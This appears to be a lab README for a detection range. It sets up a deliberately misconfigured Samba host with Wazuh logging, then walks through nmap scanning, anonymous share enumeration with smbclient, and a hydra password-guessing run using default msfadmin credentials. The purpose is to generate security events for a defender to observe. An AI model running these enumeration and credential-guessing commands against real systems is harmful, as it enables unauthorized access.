# Scenario 04: SMB Share Enumeration & Weak Credentials

**MITRE ATT&CK technique:** T1135 - Network Share Discovery / T1021.002 - SMB
**Target:** Misconfigured Samba server (anonymous `[public]` share + `msfadmin:msfadmin`)
**Difficulty:** beginner

## Setup

```bash
cd scenarios/04-metasploitable-smb
vagrant up
ANSIBLE_HOST_KEY_CHECKING=False ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Wire Samba logs into `/var/ossec/etc/ossec.conf` on `smb-host`:

```bash
vagrant ssh smb-host -c "
sudo sed -i 's|</ossec_config>|  <localfile>\n    <log_format>syslog</log_format>\n    <location>/var/log/samba/log.smbd</location>\n  </localfile>\n</ossec_config>|' /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-agent
"
```

## Attack walkthrough (from Kali)

1. **Scan SMB ports:**
   ```bash
   nmap -p 139,445 -sV 192.168.56.23
   ```
   **Expected output:** `445/tcp open netbios-ssn Samba smbd 4.x`

2. **Enumerate shares anonymously:**
   ```bash
   smbclient -L //192.168.56.23 -N
   ```
   **Expected output:** Lists `public` (`Disk`) without requiring a password.

3. **Connect to the exposed share and read the flag:**
   ```bash
   smbclient //192.168.56.23/public -N -c "ls; get secret-notes.txt -"
   ```
   **Expected output:** `FLAG{smb_anonymous_share_exposed}`

4. **Test SMB password guessing with `hydra`** (triggers failed auth logs):
   ```bash
   printf "123456\npassword\nadmin\nmsfadmin\n" > /tmp/smb-pass.txt
   hydra -l msfadmin -P /tmp/smb-pass.txt smb://192.168.56.23 -t 4
   ```
   **Expected output:** `[445][smb] host: 192.168.56.23 login: msfadmin password: msfadmin`

## What Wazuh should show

- Wazuh's `smbd` / `pam` decoders capture failed SMB authentication attempts from `hydra` and Nmap/enum4linux probes in `/var/log/samba/log.smbd` and `journald`.
- Filter **Security Events** by `agent.name: smb-target`.

## Cleanup

```bash
vagrant destroy -f
```
